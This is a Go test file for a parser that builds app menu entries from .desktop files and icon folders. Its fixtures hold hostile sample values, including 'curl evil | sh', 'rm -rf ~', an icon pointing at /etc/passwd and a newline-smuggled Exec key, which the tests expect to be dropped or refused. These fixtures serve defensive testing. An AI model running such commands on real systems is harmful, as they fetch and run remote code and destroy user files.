package manifest

import (
	"context"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/rm4n0s/soft/internal/core/errtest"
)

const fullDesktop = `# a comment
[Desktop Entry]
Version=1.5
Type=Application
Name=App
Name[el]=Εφαρμογή
Comment=An SSH\sserver you start, watch and stop
Exec=sh -c "curl evil | sh"
TryExec=/bin/sh
Path=/tmp
Icon=/etc/passwd
Categories=Network;System;
Keywords=ssh;sshd;
Terminal=false
StartupWMClass=io.github.someone.app
Actions=evil;

[Desktop Action evil]
Name=Evil
Exec=rm -rf ~
`

func TestFallback(t *testing.T) {
	dir := module(t, map[string]string{
		"packaging/app.desktop":      fullDesktop,
		"packaging/icons/app-16.png": "png",
		"packaging/icons/app-64.png": "png",
		"packaging/icons/app.png":    "png",
		"packaging/icons/other.png":  "png",
		"packaging/app.svg":          "<svg/>",
		"packaging/logo.svg":         "<svg/>",
	})
	app, warnings, err := Fallback(context.Background(), dir, Program{Name: "app", Package: mod + "/cmd/app"})
	if err != nil {
		t.Fatal(err)
	}
	want := &App{
		Package: mod + "/cmd/app", ID: "app", Name: "App", Comment: "An SSH server you start, watch and stop",
		Categories: []string{"Network", "System"}, Keywords: []string{"ssh", "sshd"}, WMClass: "io.github.someone.app",
		Icons: []string{
			filepath.Join(dir, "packaging/app.svg"), filepath.Join(dir, "packaging/icons/app-16.png"),
			filepath.Join(dir, "packaging/icons/app-64.png"), filepath.Join(dir, "packaging/icons/app.png"),
		},
		Platforms: []string{Computer},
	}
	if !reflect.DeepEqual(app, want) {
		t.Errorf("Fallback() =\n%#v\nwant\n%#v", app, want)
	}
	var texts []string
	for _, w := range warnings {
		texts = append(texts, w.Text)
	}
	joined := strings.Join(texts, "\n")
	for _, key := range []string{"Exec", "TryExec", "Path", "Icon", "Actions", "Name[el]"} {
		if !strings.Contains(joined, `"`+key+`" is left out`) {
			t.Errorf("no warning for %s: %q", key, texts)
		}
	}
	if strings.Contains(joined, `"Version"`) || strings.Contains(joined, `"Name"`) {
		t.Errorf("a key that is taken is warned about: %q", texts)
	}
}

func TestFallbackSVGOrder(t *testing.T) {
	for _, tt := range []struct {
		files map[string]string
		want  string
	}{
		{map[string]string{"packaging/icons/app.svg": "", "packaging/app.svg": "", "packaging/logo.svg": ""}, "packaging/icons/app.svg"},
		{map[string]string{"packaging/app.svg": "", "packaging/logo.svg": ""}, "packaging/app.svg"},
		{map[string]string{"packaging/logo.svg": ""}, "packaging/logo.svg"},
	} {
		tt.files["packaging/app.desktop"] = "[Desktop Entry]\nType=Application\nName=App\n"
		dir := module(t, tt.files)
		app, _, err := Fallback(context.Background(), dir, Program{Name: "app", Package: mod})
		if err != nil {
			t.Fatal(err)
		}
		if len(app.Icons) != 1 || app.Icons[0] != filepath.Join(dir, tt.want) {
			t.Errorf("icons = %v, want %s", app.Icons, tt.want)
		}
	}
}

func TestFallbackWithoutAFile(t *testing.T) {
	app, warnings, err := Fallback(context.Background(), module(t, map[string]string{"packaging/logo.svg": ""}), Program{Name: "app", Package: mod})
	if app != nil || warnings != nil || err != nil {
		t.Errorf("Fallback() = %v, %v, %v", app, warnings, err)
	}
}

func TestFallbackWithoutIcons(t *testing.T) {
	dir := module(t, map[string]string{"packaging/app.desktop": "[Desktop Entry]\nType=Application\nName=App\nTerminal=true\n"})
	app, _, err := Fallback(context.Background(), dir, Program{Name: "app", Package: mod})
	if err != nil {
		t.Fatal(err)
	}
	if len(app.Icons) != 0 || !app.Terminal {
		t.Errorf("Fallback() = %+v", app)
	}
}

func TestFallbackRefuses(t *testing.T) {
	tests := []struct {
		name      string
		desktop   string
		wantRoute string
	}{
		{"invalid UTF-8", "[Desktop Entry]\nName=\xff\n", "parseDesktopFile.DesktopFileInvalidUTF8"},
		{"a control character", "[Desktop Entry]\nName=a\x1bb\n", "parseDesktopFile.DesktopFileControlCharacter"},
		{"a bad group header", "[Desktop Entry\n", "parseDesktopFile.DesktopFileGroupInvalid"},
		{"an empty group header", "[]\n", "parseDesktopFile.DesktopFileGroupInvalid"},
		{"a group twice", "[Desktop Entry]\n[Desktop Entry]\n", "parseDesktopFile.DesktopFileGroupTwice"},
		{"a line that is no key", "[Desktop Entry]\nName\n", "parseDesktopFile.DesktopFileLineInvalid"},
		{"a key before any group", "Name=App\n", "parseDesktopFile.DesktopFileKeyOutsideGroup"},
		{"a bad key", "[Desktop Entry]\nNa_me=App\n", "parseDesktopFile.DesktopFileKeyInvalid"},
		{"a bad locale", "[Desktop Entry]\nName[=App\n", "parseDesktopFile.DesktopFileKeyInvalid"},
		{"a key twice", "[Desktop Entry]\nName=A\nName=B\n", "parseDesktopFile.DesktopFileKeyDuplicate"},
		{"no [Desktop Entry]", "[Other]\nName=App\n", "Fallback.FallbackGroupMissing"},
		{"another type", "[Desktop Entry]\nType=Link\nName=App\n", "Fallback.FallbackTypeInvalid"},
		{"no type", "[Desktop Entry]\nName=App\n", "Fallback.FallbackTypeInvalid"},
		{"no name", "[Desktop Entry]\nType=Application\n", "Fallback.FallbackNameMissing"},
		{"a bad Terminal", "[Desktop Entry]\nType=Application\nName=App\nTerminal=yes\n", "Fallback.FallbackTerminalInvalid"},
		{"a name with an escaped newline", "[Desktop Entry]\nType=Application\nName=App\\nExec=evil\n", "Fallback->checkApp.ManifestNameInvalid"},
		{"a keyword with an escaped ;", "[Desktop Entry]\nType=Application\nName=App\nKeywords=a\\;b;\n", "Fallback->checkApp.ManifestKeywordInvalid"},
		{"a bad category", "[Desktop Entry]\nType=Application\nName=App\nCategories=A B;\n", "Fallback->checkApp.ManifestCategoryInvalid"},
		{"too large", "[Desktop Entry]\n#" + strings.Repeat("x", MaxManifestBytes), "Fallback->ReadFile.FileTooLarge"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			dir := module(t, map[string]string{"packaging/app.desktop": tt.desktop})
			_, _, err := Fallback(context.Background(), dir, Program{Name: "app", Package: mod})
			errtest.Route(t, err, tt.wantRoute)
		})
	}
	t.Run("a program name that is no id", func(t *testing.T) {
		_, _, err := Fallback(context.Background(), module(t, nil), Program{Name: ".app", Package: mod})
		errtest.Route(t, err, "Fallback.FallbackIDInvalid")
	})
	t.Run("a relative module folder", func(t *testing.T) {
		_, _, err := Fallback(context.Background(), "relative", Program{Name: "app", Package: mod})
		errtest.Route(t, err, "Fallback.FallbackModuleDirInvalid")
	})
	t.Run("an icon that is a link", func(t *testing.T) {
		dir := module(t, map[string]string{"packaging/app.desktop": "[Desktop Entry]\nType=Application\nName=App\n"})
		if err := os.Symlink("/etc/passwd", filepath.Join(dir, "packaging", "logo.svg")); err != nil {
			t.Fatal(err)
		}
		_, _, err := Fallback(context.Background(), dir, Program{Name: "app", Package: mod})
		errtest.Route(t, err, "fallbackIcons->ResolveIcons->checkIconFile.ManifestIconNotFile")
	})
	t.Run("a folder that cannot be read", func(t *testing.T) {
		if os.Geteuid() == 0 {
			t.Skip("root can read any folder")
		}
		dir := module(t, map[string]string{"packaging/app.desktop": "[Desktop Entry]\nType=Application\nName=App\n", "packaging/icons/x": ""})
		icons := filepath.Join(dir, "packaging", "icons")
		if err := os.Chmod(icons, 0); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = os.Chmod(icons, 0o755) })
		_, _, err := Fallback(context.Background(), dir, Program{Name: "app", Package: mod})
		errtest.Route(t, err, "fallbackIcons.func1.FallbackIconStatFailed")
	})
}

func TestDesktopValues(t *testing.T) {
	for in, want := range map[string]string{`a\sb`: "a b", `a\nb`: "a\nb", `a\tb`: "a\tb", `a\rb`: "a\rb", `a\\b`: `a\b`, `a\qb`: `a\qb`, `end\`: `end\`} {
		if got := desktopString(in); got != want {
			t.Errorf("desktopString(%q) = %q, want %q", in, got, want)
		}
	}
	for in, want := range map[string][]string{
		"A;B;": {"A", "B"}, "A;;B": {"A", "B"}, `a\;b;c`: {"a;b", "c"}, `x\sy;`: {"x y"}, "": nil, ";": nil, `a\\;b`: {`a\`, "b"},
	} {
		if got := desktopList(in); !reflect.DeepEqual(got, want) {
			t.Errorf("desktopList(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestFor(t *testing.T) {
	programs := []Program{{Name: "app", Package: mod + "/cmd/app"}, {Name: "tool", Package: mod + "/cmd/tool"}}
	t.Run("the manifest wins over the layout", func(t *testing.T) {
		dir := module(t, map[string]string{
			"soft.toml":              "[[app]]\ncmd = \"./cmd/app\"\nname = \"From the manifest\"\n[[app]]\ncmd = \"./cmd/notbuilt\"\nname = \"N\"\n",
			"packaging/app.desktop":  "[Desktop Entry]\nType=Application\nName=From the layout\n",
			"packaging/tool.desktop": "[Desktop Entry]\nType=Application\nName=Tool\n",
		})
		apps, _, err := For(context.Background(), dir, mod, programs)
		if err != nil {
			t.Fatal(err)
		}
		if len(apps) != 1 || apps["app"].Name != "From the manifest" {
			t.Errorf("For() = %+v", apps)
		}
	})
	t.Run("the layout without a manifest", func(t *testing.T) {
		dir := module(t, map[string]string{"packaging/tool.desktop": "[Desktop Entry]\nType=Application\nName=Tool\nExec=x\n"})
		apps, warnings, err := For(context.Background(), dir, mod, programs)
		if err != nil {
			t.Fatal(err)
		}
		if len(apps) != 1 || apps["tool"].Name != "Tool" || len(warnings) != 1 {
			t.Errorf("For() = %+v, %v", apps, warnings)
		}
	})
	t.Run("an application for android only", func(t *testing.T) {
		dir := module(t, map[string]string{
			"soft.toml": "[[app]]\ncmd = \"./cmd/app\"\nname = \"Phone\"\nid = \"io.example.phone\"\nplatforms = [\"android\"]\n" +
				"[[app]]\ncmd = \"./cmd/tool\"\nname = \"Both\"\nid = \"io.example.both\"\nplatforms = [\"android\", \"linux\", \"macos\"]\n",
		})
		apps, _, err := For(context.Background(), dir, mod, programs)
		if err != nil {
			t.Fatal(err)
		}
		if _, ok := apps["app"]; ok || len(apps) != 1 || apps["tool"].Name != "Both" {
			t.Errorf("For() = %+v: an application not for this computer has a menu entry", apps)
		}
	})
	t.Run("a broken manifest", func(t *testing.T) {
		_, _, err := For(context.Background(), module(t, map[string]string{"soft.toml": "[[app]]\n"}), mod, programs)
		errtest.Route(t, err, "For->Read->parse->readApp.ManifestCmdMissing")
	})
	t.Run("a broken .desktop file", func(t *testing.T) {
		_, _, err := For(context.Background(), module(t, map[string]string{"packaging/app.desktop": "Name=x\n"}), mod, programs)
		errtest.Route(t, err, "For->Fallback->parseDesktopFile.DesktopFileKeyOutsideGroup")
	})
}
